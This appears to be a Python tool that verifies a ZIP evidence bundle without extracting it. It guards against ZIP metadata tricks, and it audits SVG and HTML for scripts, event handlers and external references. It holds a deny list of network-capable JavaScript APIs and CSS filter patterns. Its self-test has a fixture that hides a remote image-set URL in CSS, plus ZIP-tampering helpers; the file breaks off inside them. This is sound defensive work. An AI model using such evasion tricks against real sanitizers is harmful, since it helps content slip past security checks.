#!/usr/bin/env python3
"""Offline GH-5821 bundle verifier. Standard library only; never extracts ZIP members."""
import argparse, hashlib, json, os, re, shutil, stat, struct, subprocess, sys, tempfile, zipfile, zlib
import xml.etree.ElementTree as ET
from html.parser import HTMLParser
from pathlib import PurePosixPath

FILES = {"README.md", "architecture.svg", "architecture.png", "incident-5820-evidence.md", "pilot-video.html", "pilot-video.mp4", "scene-01.svg", "scene-02.svg", "scene-03.svg", "video-contact-sheet.png", "verification.json", "SHA256SUMS"}
SCENES = {"scene-01.svg", "scene-02.svg", "scene-03.svg"}
MAX_ARCHIVE_BYTES = 32 * 1024 * 1024
MAX_CENTRAL_DIRECTORY_BYTES = 256 * 1024
MAX_ARCHIVE_ENTRIES = len(FILES)
SAFE_PLAYER_SCRIPT_SHA256 = "2452c098fcc268bcc994a22fbf14f472a8bec0781b07b9938e03d9155262f3b4"

class Reject(ValueError): pass

def preflight_archive(path):
    """Bound ZIP size and central-directory metadata before ZipFile parses entries."""
    try:
        size = os.path.getsize(path)
    except OSError as e:
        raise Reject(f"cannot stat archive: {e}") from e
    if size > MAX_ARCHIVE_BYTES:
        raise Reject("compressed archive size limit exceeded")
    if size < 22:
        raise Reject("invalid ZIP: end-of-central-directory missing")
    try:
        with open(path, "rb") as stream:
            stream.seek(max(0, size - 65557))
            tail = stream.read()
    except OSError as e:
        raise Reject(f"cannot read archive: {e}") from e
    signature = b"PK\x05\x06"
    pos = tail.rfind(signature)
    eocd = None
    while pos >= 0:
        if len(tail) - pos >= 22:
            disk, cd_disk, disk_entries, total_entries, cd_size, cd_offset, comment_len = struct.unpack_from("<HHHHIIH", tail, pos + 4)
            if pos + 22 + comment_len == len(tail):
                eocd = (pos, disk, cd_disk, disk_entries, total_entries, cd_size, cd_offset)
                break
        pos = tail.rfind(signature, 0, pos)
    if eocd is None:
        raise Reject("invalid ZIP: end-of-central-directory missing or malformed")
    pos, disk, cd_disk, disk_entries, total_entries, cd_size, cd_offset = eocd
    if disk != 0 or cd_disk != 0 or disk_entries != total_entries:
        raise Reject("multi-disk ZIP archives are forbidden")
    if total_entries == 0xFFFF or cd_size == 0xFFFFFFFF or cd_offset == 0xFFFFFFFF:
        raise Reject("ZIP64 archives are not accepted by this bounded verifier")
    if total_entries > MAX_ARCHIVE_ENTRIES:
        raise Reject("archive entry-count limit exceeded")
    if total_entries != len(FILES):
        raise Reject(f"archive entry-count mismatch: expected {len(FILES)}, got {total_entries}")
    if cd_size > MAX_CENTRAL_DIRECTORY_BYTES:
        raise Reject("central-directory size limit exceeded")
    absolute_eocd = size - len(tail) + pos
    if cd_offset + cd_size > absolute_eocd:
        raise Reject("invalid ZIP: central directory overlaps end record")
    return cd_offset

def validate_member_layout(stream, infos, central_directory_offset):
    """Reject local-member regions that overlap the central directory or each other."""
    regions = []
    for info in infos:
        start = info.header_offset
        if start < 0 or start + 30 > central_directory_offset:
            raise Reject(f"ZIP local header overlaps central directory: {info.filename!r}")
        stream.seek(start)
        header = stream.read(30)
        if len(header) != 30:
            raise Reject(f"truncated ZIP local header: {info.filename!r}")
        fields = struct.unpack("<IHHHHHIIIHH", header)
        signature, _version, flags, method, _mtime, _mdate, crc, compressed_size, file_size, name_len, extra_len = fields
        if signature != 0x04034B50:
            raise Reject(f"invalid ZIP local header: {info.filename!r}")
        if flags != info.flag_bits or method != info.compress_type:
            raise Reject(f"ZIP local/central header mismatch: {info.filename!r}")
        if compressed_size == 0xFFFFFFFF or file_size == 0xFFFFFFFF:
            raise Reject(f"ZIP64 local member is not supported: {info.filename!r}")
        data_start = start + 30 + name_len + extra_len
        data_end = data_start + info.compress_size
        if data_start > central_directory_offset or data_end > central_directory_offset:
            raise Reject(f"ZIP member data overlaps central directory: {info.filename!r}")
        if not flags & 0x8:
            if (crc, compressed_size, file_size) != (info.CRC, info.compress_size, info.file_size):
                raise Reject(f"ZIP local/central size or CRC mismatch: {info.filename!r}")
            region_end = data_end
        else:
            if crc not in (0, info.CRC) or compressed_size not in (0, info.compress_size) or file_size not in (0, info.file_size):
                raise Reject(f"ZIP local/central descriptor header mismatch: {info.filename!r}")
            available = central_directory_offset - data_end
            if available < 12:
                raise Reject(f"ZIP data descriptor overlaps central directory: {info.filename!r}")
            stream.seek(data_end)
            descriptor = stream.read(min(16, available))
            matched_length = None
            if len(descriptor) >= 16 and struct.unpack_from("<I", descriptor, 0)[0] == 0x08074B50:
                _sig, desc_crc, desc_compressed, desc_file = struct.unpack_from("<IIII", descriptor, 0)
                if (desc_crc, desc_compressed, desc_file) == (info.CRC, info.compress_size, info.file_size):
                    matched_length = 16
            if matched_length is None and len(descriptor) >= 12:
                desc_crc, desc_compressed, desc_file = struct.unpack_from("<III", descriptor, 0)
                if (desc_crc, desc_compressed, desc_file) == (info.CRC, info.compress_size, info.file_size):
                    matched_length = 12
            if matched_length is None:
                raise Reject(f"ZIP data descriptor mismatch: {info.filename!r}")
            region_end = data_end + matched_length
        if region_end > central_directory_offset:
            raise Reject(f"ZIP member region overlaps central directory: {info.filename!r}")
        regions.append((start, region_end, info.filename))

    regions.sort()
    cursor = 0
    previous_name = None
    for start, end, name in regions:
        if start < cursor:
            raise Reject(f"overlapping ZIP member regions: {previous_name!r} and {name!r}")
        if start > cursor:
            raise Reject(f"unaccounted ZIP bytes before member: {name!r}")
        cursor = end
        previous_name = name
    if cursor != central_directory_offset:
        raise Reject("unaccounted ZIP bytes before central directory")

def safe_member(info):
    name = info.filename
    # zipfile truncates central-directory names at NUL in ZipInfo.filename;
    # reject any normalization before comparing against the local header.
    if info.orig_filename != name:
        raise Reject(f"ZIP central-directory filename normalization forbidden: {name!r}")
    if not name or name.startswith(("/", "\\")) or "\\" in name:
        raise Reject(f"unsafe archive path: {name!r}")
    if PurePosixPath(name).is_absolute() or any(p in ("", ".", "..") for p in name.split("/")):
        raise Reject(f"unsafe archive path: {name!r}")
    # The low byte carries DOS attributes even when the creator is DOS/FAT
    # (create_system == 0); bit 0x10 marks a directory.
    if info.external_attr & 0x10:
        raise Reject(f"ZIP directory/file type mismatch: {name!r}")
    unix_mode = (info.external_attr >> 16) & 0xffff
    member_type = stat.S_IFMT(unix_mode)
    if stat.S_ISLNK(unix_mode):
        raise Reject(f"symlink member forbidden: {name!r}")
    if member_type == stat.S_IFDIR or info.is_dir() or name.endswith("/"):
        raise Reject(f"ZIP directory/file type mismatch: {name!r}")
    if member_type not in (0, stat.S_IFREG):
        raise Reject(f"unsupported ZIP member type: {name!r}")
    if info.compress_type not in (zipfile.ZIP_STORED, zipfile.ZIP_DEFLATED):
        raise Reject(f"unsupported ZIP compression method: {info.compress_type}")
    if info.flag_bits & 0x1:
        raise Reject(f"encrypted ZIP member forbidden: {name!r}")
    # Accept only UTF-8 names, data descriptors, and DEFLATE option bits.
    allowed_flags = 0x0808 | (0x0006 if info.compress_type == zipfile.ZIP_DEFLATED else 0)
    if info.flag_bits & ~allowed_flags:
        raise Reject(f"unsupported ZIP general-purpose flags: {info.flag_bits:#06x}")

def validate_unicode_path_extra(extra, raw_name, expected_name, header_label):
    """Validate Info-ZIP Unicode Path metadata against the raw ZIP name."""
    cursor = 0
    unicode_name = None
    while cursor < len(extra):
        if len(extra) - cursor < 4:
            raise Reject(f"truncated ZIP {header_label} extra-field header")
        field_id, field_size = struct.unpack_from("<HH", extra, cursor)
        cursor += 4
        end = cursor + field_size
        if end > len(extra):
            raise Reject(f"truncated ZIP {header_label} extra field")
        field = extra[cursor:end]
        cursor = end
        if field_id != 0x7075:
            continue
        if unicode_name is not None:
            raise Reject(f"duplicate ZIP {header_label} Unicode Path field")
        if len(field) < 5:
            raise Reject(f"malformed ZIP {header_label} Unicode Path field")
        if field[0] != 1:
            raise Reject(f"unsupported ZIP {header_label} Unicode Path version")
        stored_crc = struct.unpack_from("<I", field, 1)[0]
        actual_crc = zlib.crc32(raw_name) & 0xFFFFFFFF
        if stored_crc != actual_crc:
            raise Reject(f"ZIP {header_label} Unicode Path filename CRC mismatch")
        try:
            unicode_name = field[5:].decode("utf-8")
        except UnicodeDecodeError as e:
            raise Reject(f"invalid ZIP {header_label} Unicode Path UTF-8") from e
        if unicode_name != expected_name:
            raise Reject(f"ZIP {header_label} Unicode Path filename mismatch")
    return unicode_name

def read_member_bounded(stream, info):
    """Read stored/deflated members while bounding actual output by declared size."""
    stream.seek(info.header_offset)
    header = stream.read(30)
    if len(header) != 30:
        raise Reject(f"truncated ZIP local header: {info.filename!r}")
    fields = struct.unpack("<IHHHHHIIIHH", header)
    signature, _version, flags, method, _mtime, _mdate, crc, compressed_size, file_size, name_len, extra_len = fields
    if signature != 0x04034B50:
        raise Reject(f"invalid ZIP local header: {info.filename!r}")
    if flags != info.flag_bits or method != info.compress_type:
        raise Reject(f"ZIP local/central header mismatch: {info.filename!r}")
    if compressed_size == 0xFFFFFFFF or file_size == 0xFFFFFFFF:
        raise Reject(f"ZIP64 local member is not supported: {info.filename!r}")
    raw_name = stream.read(name_len)
    if len(raw_name) != name_len:
        raise Reject(f"truncated ZIP local filename: {info.filename!r}")
    extra = stream.read(extra_len)
    if len(extra) != extra_len:
        raise Reject(f"truncated ZIP local extra field: {info.filename!r}")
    encoding = "utf-8" if flags & 0x800 else "cp437"
    try:
        local_name = raw_name.decode(encoding)
    except UnicodeDecodeError as e:
        raise Reject(f"invalid ZIP local filename encoding: {info.filename!r}") from e
    if local_name != info.filename:
        raise Reject(f"ZIP local/central filename mismatch: {info.filename!r}")
    local_unicode_name = validate_unicode_path_extra(extra, raw_name, info.filename, "local")
    try:
        central_raw_name = info.filename.encode(encoding)
    except UnicodeEncodeError as e:
        raise Reject(f"invalid ZIP central filename encoding: {info.filename!r}") from e
    central_unicode_name = validate_unicode_path_extra(info.extra, central_raw_name, info.filename, "central")
    if (local_unicode_name is None) != (central_unicode_name is None):
        raise Reject(f"ZIP local/central Unicode Path metadata mismatch: {info.filename!r}")
    if local_unicode_name != central_unicode_name:
        raise Reject(f"ZIP local/central Unicode Path filename mismatch: {info.filename!r}")
    if not flags & 0x8 and (crc, compressed_size, file_size) != (info.CRC, info.compress_size, info.file_size):
        raise Reject(f"ZIP local/central size or CRC mismatch: {info.filename!r}")

    remaining = info.compress_size
    output = bytearray()
    if info.compress_type == zipfile.ZIP_STORED:
        if info.compress_size != info.file_size:
            raise Reject(f"stored ZIP size mismatch: {info.filename!r}")
        while remaining:
            chunk = stream.read(min(65536, remaining))
            if not chunk:
                raise Reject(f"truncated ZIP member: {info.filename!r}")
            remaining -= len(chunk)
            output.extend(chunk)
    else:
        decoder = zlib.decompressobj(-15)
        while remaining:
            chunk = stream.read(min(65536, remaining))
            if not chunk:
                raise Reject(f"truncated ZIP member: {info.filename!r}")
            remaining -= len(chunk)
            pending = chunk
            while pending:
                allowance = info.file_size - len(output) + 1
                piece = decoder.decompress(pending, allowance)
                output.extend(piece)
                if len(output) > info.file_size:
                    raise Reject(f"actual ZIP member exceeds declared size: {info.filename!r}")
                if decoder.unused_data:
                    raise Reject(f"trailing compressed data: {info.filename!r}")
                next_pending = decoder.unconsumed_tail
                if next_pending and not piece:
                    raise Reject(f"ZIP decompressor made no progress: {info.filename!r}")
                pending = next_pending
        if not decoder.eof or decoder.unused_data or decoder.unconsumed_tail:
            raise Reject(f"incomplete or trailing DEFLATE stream: {info.filename!r}")

    if len(output) != info.file_size:
        raise Reject(f"actual ZIP member size mismatch: {info.filename!r}")
    if zlib.crc32(output) & 0xFFFFFFFF != info.CRC:
        raise Reject(f"ZIP CRC mismatch: {info.filename!r}")
    return bytes(output)

def strip_css_comments(value):
    """Remove CSS comments outside strings before applying token-level policy checks."""
    output = []
    quote = None
    index = 0
    while index < len(value):
        char = value[index]
        if quote:
            output.append(char)
            if char == quote:
                quote = None
            elif char == "\\" and index + 1 < len(value):
                index += 1
                output.append(value[index])
        elif char in ("'", '"'):
            quote = char
            output.append(char)
        elif value.startswith("/*", index):
            end = value.find("*/", index + 2)
            if end < 0:
                break
            index = end + 1
        else:
            output.append(char)
        index += 1
    return "".join(output)

def mask_css_strings(value):
    """Blank quoted CSS strings while preserving offsets for token recognition."""
    output = list(value)
    quote = None
    index = 0
    while index < len(value):
        char = value[index]
        if quote:
            output[index] = " "
            if char == "\\" and index + 1 < len(value):
                index += 1
                output[index] = " "
            elif char == quote:
                quote = None
        elif char in ("'", '"'):
            quote = char
            output[index] = " "
        index += 1
    return "".join(output)

def css_reference_errors(value):
    errors = []
    value = strip_css_comments(value)
    if "\\" in value:
        errors.append("CSS escapes are forbidden")
    tokens = mask_css_strings(value)
    if re.search(r"(?i)(?:-webkit-)?image-set\s*\(", tokens):
        errors.append("CSS image-set references are forbidden")
    if re.search(r"(?i)@import\b", tokens):
        errors.append("CSS imports are forbidden")
    for match in re.finditer(r"(?i)url\s*\(", tokens):
        open_paren = match.end() - 1
        depth = 1
        quote = None
        index = open_paren + 1
        while index < len(value) and depth:
            char = value[index]
            if quote:
                if char == "\\" and index + 1 < len(value):
                    index += 1
                elif char == quote:
                    quote = None
            elif char in ("'", '"'):
                quote = char
            elif char == "(":
                depth += 1
            elif char == ")":
                depth -= 1
            index += 1
        if depth:
            errors.append("malformed CSS URL")
            continue
        target = value[open_paren + 1:index - 1].strip().strip("'\"").strip()
        if not target.startswith("#"):
            errors.append("non-fragment CSS URL")
    return errors

# SVG presentation attributes are CSS-valued resource slots, not arbitrary XML text.
# Keep this allowlist narrow; style declarations are handled only by css_reference_errors().
SVG_RESOURCE_PRESENTATION_ATTRIBUTES = frozenset({
    "fill", "stroke", "filter", "clip-path", "mask", "color-profile",
    "marker", "marker-start", "marker-mid", "marker-end", "cursor",
})

def svg_presentation_reference_errors(value):
    normalized = strip_css_comments(value)
    errors = []
    # CSS escapes can hide a scheme inside url(); reject escapes only in these
    # resource-capable SVG presentation attributes, never in arbitrary XML text.
    if "\\" in normalized:
        errors.append("CSS escapes are forbidden")
    tokens = mask_css_strings(normalized)
    for match in re.finditer(r"(?i)url\s*\(", tokens):
        open_paren = match.end() - 1
        depth = 1
        quote = None
        index = open_paren + 1
        while index < len(normalized) and depth:
            char = normalized[index]
            if quote:
                if char == "\\" and index + 1 < len(normalized):
                    index += 1
                elif char == quote:
                    quote = None
            elif char in ("'", '"'):
                quote = char
            elif char == "(":
                depth += 1
            elif char == ")":
                depth -= 1
            index += 1
        if depth:
            errors.append("malformed CSS URL")
            continue
        target = normalized[open_paren + 1:index - 1].strip().strip("'\"").strip()
        if not target.startswith("#"):
            errors.append("non-fragment CSS URL")
    return errors

class HTMLAudit(HTMLParser):
    INERT_SCRIPT_ANCESTORS = {"template", "textarea", "title"}
    UNSUPPORTED_TEXT_CONTEXT_TAGS = {"noscript", "xmp", "noembed", "noframes", "plaintext", "template", "textarea", "title"}
    URL_ATTRIBUTES = {"src", "href", "poster", "action", "formaction", "srcset", "imagesrcset", "xlink:href"}
    NETWORK_TRIGGER_ATTRIBUTES = {"ping", "attributionsrc", "manifest"}
    REMOTE_URL = re.compile(r"(?i)^(?:[a-z][a-z0-9+.-]*:|//)")
    ACTIVE_TAGS = {"svg", "iframe", "object", "embed", "applet", "portal", "frame", "frameset"}
    VOID_TAGS = {"area", "base", "br", "col", "embed", "hr", "img", "input", "link", "meta", "param", "source", "track", "wbr"}
    def __init__(self):
        super().__init__(); self.errors=[]; self.refs=set(); self.stack=[]; self.css_depth=0; self.script_blocks=[]; self.script_attributes=[]; self._script_index=None
    def handle_starttag(self, tag, attrs):
        tag = tag.lower()
        keys = [key.lower() for key, _ in attrs]
        if len(keys) != len(set(keys)):
            self.errors.append(f"{tag}=duplicate HTML attribute")
        attr_map = {key.lower(): value for key, value in attrs}
        if tag in self.UNSUPPORTED_TEXT_CONTEXT_TAGS:
            self.errors.append(f"{tag}=unsupported HTML text context")
        if tag == "script":
            # HTMLParser tokenizes tags inside template/RCDATA contexts more eagerly
            # than browsers. Do not count those inert descendants as executable scripts.
            if not any(parent in self.INERT_SCRIPT_ANCESTORS for parent in self.stack):
                self.script_attributes.append(tuple((key.lower(), value) for key, value in attrs))
                self.script_blocks.append("")
                self._script_index = len(self.script_blocks) - 1
            else:
                self._script_index = None
        if tag in self.ACTIVE_TAGS:
            self.errors.append(f"{tag}=active embedded content")
        if tag == "base":
            self.errors.append("base=base URL override forbidden")
        if "srcdoc" in attr_map:
            self.errors.append(f"{tag}[srcdoc]=embedded HTML")
        if tag == "object" and attr_map.get("data"):
            self.errors.append("object[data]=embedded content")
        if tag == "meta" and "http-equiv" in attr_map and attr_map["http-equiv"] is None:
            self.errors.append("meta[http-equiv]=missing attribute value")
        elif tag == "meta" and (attr_map.get("http-equiv") or "").strip().lower() == "refresh":
            self.errors.append("meta[http-equiv]=refresh navigation")
        if tag == "link" and "rel" in attr_map and attr_map["rel"] is None:
            self.errors.append("link[rel]=missing attribute value")
        elif tag == "link" and "import" in (attr_map.get("rel") or "").lower().split():
            self.errors.append("link[rel]=HTML import")
        if tag == "style": self.css_depth += 1
        if tag not in self.VOID_TAGS: self.stack.append(tag)
        for key, value in attrs:
            key = key.lower()
            if re.match(r"(?i)^on[a-z]", key):
                self.errors.append(f"{tag}[{key}]=active event handler")
            if key in self.NETWORK_TRIGGER_ATTRIBUTES:
                self.errors.append(f"{tag}[{key}]=network-triggering attribute forbidden")
            if key == "background":
                self.errors.append(f"{tag}[background]=legacy resource URL forbidden")
                continue
            if key in self.URL_ATTRIBUTES and not value:
                self.errors.append(f"{tag}[{key}]=empty URL forbidden")
                continue
            if not value: continue
            if key in self.URL_ATTRIBUTES:
                candidates = value.split(",") if key in {"srcset", "imagesrcset"} else [value]
                for candidate in candidates:
                    candidate = candidate.strip()
                    # Only srcset has descriptors after the URL; other URL attributes
                    # must match the allowlist as a complete value.
                    url = candidate.split()[0] if key in {"srcset", "imagesrcset"} and candidate else candidate
                    local_fragment = re.fullmatch(r"#[^\s#]+", url) is not None
                    local_scene = re.fullmatch(r"scene-0[1-3]\.svg", url) is not None
                    if self.REMOTE_URL.match(url) or not (local_fragment or local_scene):
                        self.errors.append(f"{tag}[{key}]=unsafe local or external URL")
            if key == "style":
                for error in css_reference_errors(value):
                    self.errors.append(f"{tag}[style]={error}")
            if key == "src" and re.fullmatch(r"scene-0[1-3]\.svg", value): self.refs.add(value)
    def handle_startendtag(self, tag, attrs):
        tag = tag.lower()
        self.handle_starttag(tag, attrs)
        # HTML ignores the self-closing flag on non-void HTML elements.
        # HTMLParser does not enter raw-text mode for <style/>, so popping it
        # here could hide following CSS from the style-block audit.
        if tag not in self.VOID_TAGS:
            self.errors.append(f"{tag}=self-closing syntax forbidden for non-void HTML element")
    def handle_endtag(self, tag):
        tag = tag.lower()
        if not self.stack or self.stack[-1] != tag:
            self.errors.append(f"{tag}=malformed HTML nesting")
            return
        self.stack.pop()
        if tag == "script": self._script_index = None
        if tag == "style": self.css_depth = max(0, self.css_depth - 1)
    def handle_data(self, data):
        if self._script_index is not None:
            self.script_blocks[self._script_index] += data
        if self.css_depth:
            for error in css_reference_errors(data):
                self.errors.append(f"style={error}")
    def close(self):
        super().close()
        if self.stack: self.errors.append("HTML=unclosed element")

def verify(path, require_ffprobe=False):
    central_directory_offset = preflight_archive(path)
    try: z = zipfile.ZipFile(path)
    except (OSError, zipfile.BadZipFile, EOFError) as e: raise Reject(f"invalid ZIP: {e}") from e
    with z:
        infos=z.infolist(); listed=[i.filename for i in infos]
        if len(listed)!=len(set(listed)): raise Reject("duplicate ZIP member names")
        for i in infos: safe_member(i)
        if sum(i.file_size for i in infos)>16*1024*1024 or any(i.file_size>8*1024*1024 for i in infos): raise Reject("archive/member size limit exceeded")
        names=set(listed)
        if names!=FILES: raise Reject(f"file set mismatch; missing={sorted(FILES-names)}, extra={sorted(names-FILES)}")
        # Validate physical member boundaries before reading payload bytes; never extract.
        try:
            with open(path, "rb") as archive_stream:
                validate_member_layout(archive_stream, infos, central_directory_offset)
                data={i.filename:read_member_bounded(archive_stream,i) for i in infos}
        except (RuntimeError, NotImplementedError, EOFError, zipfile.BadZipFile, OSError, ValueError, zlib.error) as e:
            raise Reject(f"cannot read ZIP member: {type(e).__name__}: {e}") from e
    try: manifest=data["SHA256SUMS"].decode("utf-8")
    except UnicodeDecodeError: raise Reject("SHA256SUMS is not UTF-8")
    hashes={}
    for line_no,line in enumerate(manifest.splitlines(),1):
        m=re.fullmatch(r"([0-9a-f]{64})  ([A-Za-z0-9._-]+)",line)
        if not m: raise Reject(f"invalid SHA256SUMS line {line_no}")
        digest,name=m.groups()
        if name in hashes or name not in names or name=="SHA256SUMS": raise Reject(f"invalid manifest member: {name}")
        hashes[name]=digest
    if set(hashes)!=names-{"SHA256SUMS"}: raise Reject("SHA256SUMS coverage mismatch")
    for n,digest in hashes.items():
        if hashlib.sha256(data[n]).hexdigest()!=digest: raise Reject(f"SHA-256 mismatch: {n}")
    for n in {"architecture.svg",*SCENES}:
        # Inspect and parse the same strict UTF-8 representation.
        try: svg_text=data[n].decode("utf-8-sig")
        except UnicodeDecodeError as e: raise Reject(f"SVG is not UTF-8: {n}") from e
        if svg_text.startswith("\ufeff"):
            raise Reject(f"SVG contains repeated UTF-8 BOM: {n}")
        if "\x00" in svg_text:
            raise Reject(f"SVG contains NUL: {n}")
        declaration_encoding = re.match(r"""\A<\?xml\s+[^?]*?\bencoding\s*=\s*(['"])([^'"]+)\1""", svg_text, re.I)
        if declaration_encoding and declaration_encoding.group(2).lower() != "utf-8":
            raise Reject(f"SVG encoding declaration must be UTF-8: {n}")
        if re.search(r"(?is)<\?xml-stylesheet\b|<!DOCTYPE\b|<!ENTITY\b", svg_text):
            raise Reject(f"SVG DTD/entity/stylesheet processing instruction forbidden: {n}")
        try: root=ET.fromstring(svg_text)
        except ET.ParseError as e: raise Reject(f"invalid SVG XML {n}: {e}")
        expected=("1600","900") if n=="architecture.svg" else ("960","540")
        if root.tag != "{http://www.w3.org/2000/svg}svg" or (root.attrib.get("width"),root.attrib.get("height"))!=expected: raise Reject(f"invalid SVG namespace/root/dimensions: {n}")
        for el in root.iter():
            tag_name=el.tag.rsplit("}",1)[-1].lower()
            if tag_name in {"script","foreignobject","animate","set","animatemotion","animatetransform","discard"}:
                raise Reject(f"active SVG element: {n}:{tag_name}")
            for key,value in el.attrib.items():
                if re.match(r"(?i)^on[a-z]",key): raise Reject(f"SVG event handler: {n}:{key}")
                if key.endswith("}base"): raise Reject(f"SVG xml:base is forbidden: {n}")
                if key=="href" or key.endswith("}href"):
                    if not value.strip():
                        raise Reject(f"empty SVG href: {n}")
                    if not re.fullmatch(r"#[^\s#]+", value.strip()):
                        raise Reject(f"non-fragment SVG href: {n}")
                attr_name = key.rsplit("}",1)[-1].lower()
                if attr_name == "style":
                    errors=css_reference_errors(value)
                    if errors: raise Reject(f"unsafe SVG style attribute: {n}: {errors}")
                elif attr_name in SVG_RESOURCE_PRESENTATION_ATTRIBUTES:
                    errors=svg_presentation_reference_errors(value)
                    if errors: raise Reject(f"unsafe SVG presentation reference: {n}:{attr_name}: {errors}")
            if tag_name == "style":
                if len(el): raise Reject(f"nested SVG style content forbidden: {n}")
                if el.text:
                    errors=css_reference_errors(el.text)
                    if errors: raise Reject(f"unsafe SVG CSS style block: {n}: {errors}")
    try: html=data["pilot-video.html"].decode("utf-8")
    except UnicodeDecodeError as e: raise Reject(f"HTML is not UTF-8: {e}") from e
    audit=HTMLAudit(); audit.feed(html); audit.close()
    if audit.errors: raise Reject("HTML external/active references: "+"; ".join(audit.errors))
    script_blocks=audit.script_blocks
    if len(script_blocks) != 1 or len(audit.script_attributes) != 1:
        raise Reject("HTML must contain exactly one parsed inline script")
    if audit.script_attributes[0]:
        raise Reject("HTML pinned inline script attributes are forbidden")
    if audit.refs!={"scene-01.svg"} or "scene-0${n}.svg" not in script_blocks[0]:
        raise Reject("HTML scene references mismatch")
    network_api=re.compile(r"(?i)\b(?:fetch|XMLHttpRequest|WebSocket|EventSource|sendBeacon|importScripts|import|export)\b|navigator\s*\.\s*serviceWorker|new\s+(?:Worker|SharedWorker|Image|Audio)\b|window\s*\.\s*open\b|(?:window\s*\.\s*)?location\b|document\s*\.\s*location|(?:https?|file|data|javascript|blob|ftp)\s*:")
    if any(network_api.search(block) for block in script_blocks): raise Reject("HTML inline script contains network/worker API")
    # Regex denylisting cannot establish that arbitrary JavaScript is inert. Accept only
    # the exact reviewed local scene selector; all other inline script bytes fail closed.
    if hashlib.sha256(script_blocks[0].strip().encode("utf-8")).hexdigest() != SAFE_PLAYER_SCRIPT_SHA256:
        raise Reject("HTML inline script is not the pinned local scene selector")
    # CSS is audited only in parsed style attributes and style blocks by HTMLAudit.
    mp4=data["pilot-video.mp4"]
    if b"ftyp" not in mp4[:32]: raise Reject("MP4 ISO-BMFF ftyp header missing")
    probe=shutil.which("ffprobe")
    if not probe and require_ffprobe: raise Reject("ffprobe required but unavailable")
    media="header-only (ffprobe unavailable)"
    if probe:
        with tempfile.NamedTemporaryFile(suffix=".mp4") as f:
            f.write(mp4); f.flush()
            try: raw=subprocess.check_output([probe,"-v","error","-select_streams","v:0","-show_entries","stream=codec_name,width,height,r_frame_rate,nb_frames:format=duration","-of","json",f.name],stderr=subprocess.STDOUT,timeout=15)
            except (subprocess.CalledProcessError,subprocess.TimeoutExpired) as e: raise Reject(f"ffprobe failed: {e}")
        try: obj=json.loads(raw); s=obj["streams"][0]; duration=float(obj["format"]["duration"])
        except (ValueError,KeyError,IndexError) as e: raise Reject(f"incomplete ffprobe output: {e}")
        actual=(s.get("codec_name"),s.get("width"),s.get("height"),s.get("r_frame_rate"),s.get("nb_frames"))
        if actual!=("h264",960,540,"12/1","72") or abs(duration-6)>0.001: raise Reject(f"unexpected MP4 stream: {actual}, duration={duration}")
        media={"codec":"h264","width":960,"height":540,"fps":"12/1","frames":72,"duration":6.0}
    return {"result":"PASS","archive_files":len(names),"sha256_entries_verified":len(hashes),"svg_xml":4,"html_scenes":3,"mp4":media,"extraction_performed":False}

def self_test():
    # Adversarial ZIP metadata tests for this verifier only, not adm-zip/HyperFrames.
    with tempfile.TemporaryDirectory() as d:
        results={}
        base=d+"/fixture.zip"
        blobs={n:b"fixture" for n in FILES-{"SHA256SUMS"}}
        blobs["architecture.svg"]=b'<svg xmlns="http://www.w3.org/2000/svg" width="1600" height="900"/>'
        for n in SCENES: blobs[n]=b'<svg xmlns="http://www.w3.org/2000/svg" width="960" height="540"><defs><linearGradient id="local"/><marker id="arrow"/></defs><rect style="fill:url(#local)" marker="url(#arrow)"/></svg>'
        blobs["pilot-video.html"]=b'<div style="background:url(#local)"></div><div style="content:&quot;image/**/-set(url(https://example.invalid/x))&quot;"></div><img src="scene-01.svg"/><script>const pattern="scene-0${n}.svg";const files=["scene-01.svg","scene-02.svg","scene-03.svg"];const i=Number(n)-1;img.src=Number.isInteger(i)&&i>=0&&i<files.length?files[i]:"scene-01.svg";</script>'
        blobs["pilot-video.mp4"]=bytes.fromhex("00000018667479706d7034320000000069736f6d")
        def write(path,items):
            vals=dict(items); vals.pop("SHA256SUMS",None)
            vals["SHA256SUMS"]="".join(f"{hashlib.sha256(v).hexdigest()}  {k}\n" for k,v in sorted(vals.items())).encode()
            with zipfile.ZipFile(path,"w") as out:
                for n,v in vals.items(): out.writestr(n,v)
        write(base,blobs)
        with zipfile.ZipFile(base) as seed:
            full_blobs={n:seed.read(n) for n in seed.namelist()}
        from unittest.mock import patch
        with patch("shutil.which", return_value=None):
            synthetic = verify(base)
        if synthetic.get("result") != "PASS":
            raise AssertionError(f"synthetic positive fixture failed: {synthetic!r}")

        # A non-seekable output forces ZIP data descriptors; valid descriptors
        # are part of the physical member region and must remain accepted.
        descriptor_path = d + "/data_descriptor_positive.zip"
        class NonSeekableWriter:
            def __init__(self, raw): self.raw = raw
            def write(self, value): return self.raw.write(value)
            def tell(self): return self.raw.tell()
            def flush(self): return self.raw.flush()
        descriptor_items = dict(full_blobs)
        with open(descriptor_path, "wb") as raw:
            with zipfile.ZipFile(NonSeekableWriter(raw), "w", compression=zipfile.ZIP_DEFLATED) as out:
                for name, body in descriptor_items.items(): out.writestr(name, body)
        with patch("shutil.which", return_value=None):
            descriptor_outcome = verify(descriptor_path)
        if descriptor_outcome.get("result") != "PASS":
            raise AssertionError(f"data_descriptor_positive: expected PASS, got {descriptor_outcome!r}")
        results["data_descriptor_positive"] = "ACCEPTED_AS_EXPECTED"
        def mutated(name,extra=None,change=None,refresh=False,compression=zipfile.ZIP_STORED):
            items=dict(full_blobs)
            if change: change(items)
            if refresh:
                body={k:v for k,v in items.items() if k!="SHA256SUMS"}
                items["SHA256SUMS"]="".join(f"{hashlib.sha256(v).hexdigest()}  {k}\n" for k,v in sorted(body.items())).encode()
            path=d+"/"+name+".zip"
            with zipfile.ZipFile(path,"w",compression=compression) as out:
                for n,v in items.items(): out.writestr(n,v)
                if extra: extra(out)
            return path
        def patch_central(path, member, field_offset, fmt, value):
            raw=bytearray(open(path,"rb").read()); pos=0; found=False
            while True:
                pos=raw.find(b"PK\x01\x02",pos)
                if pos<0: break
                name_len,extra_len,comment_len=struct.unpack_from("<HHH",raw,pos+28)
                name=raw[pos+46:pos+46+name_len].decode("utf-8")
                if name==member:
                    struct.pack_into(fmt,raw,pos+field_offset,value); found=True; break
                pos += 46+name_len+extra_len+comment_len
            if not found: raise AssertionError(f"central entry not found: {member}")
            open(path,"wb").write(raw)
        def patch_local(path, member, field_offset, fmt, value):
            with zipfile.ZipFile(path) as zf:
                pos=zf.getinfo(member).header_offset
            raw=bytearray(open(path,"rb").read())
            struct.pack_into(fmt,raw,pos+field_offset,value)
            open(path,"wb").write(raw)
        def patch_central_name_suffix(path, member, suffix):
            raw=bytearray(open(path,"rb").read())
            pos=raw.find(b"PK\x01\x02")
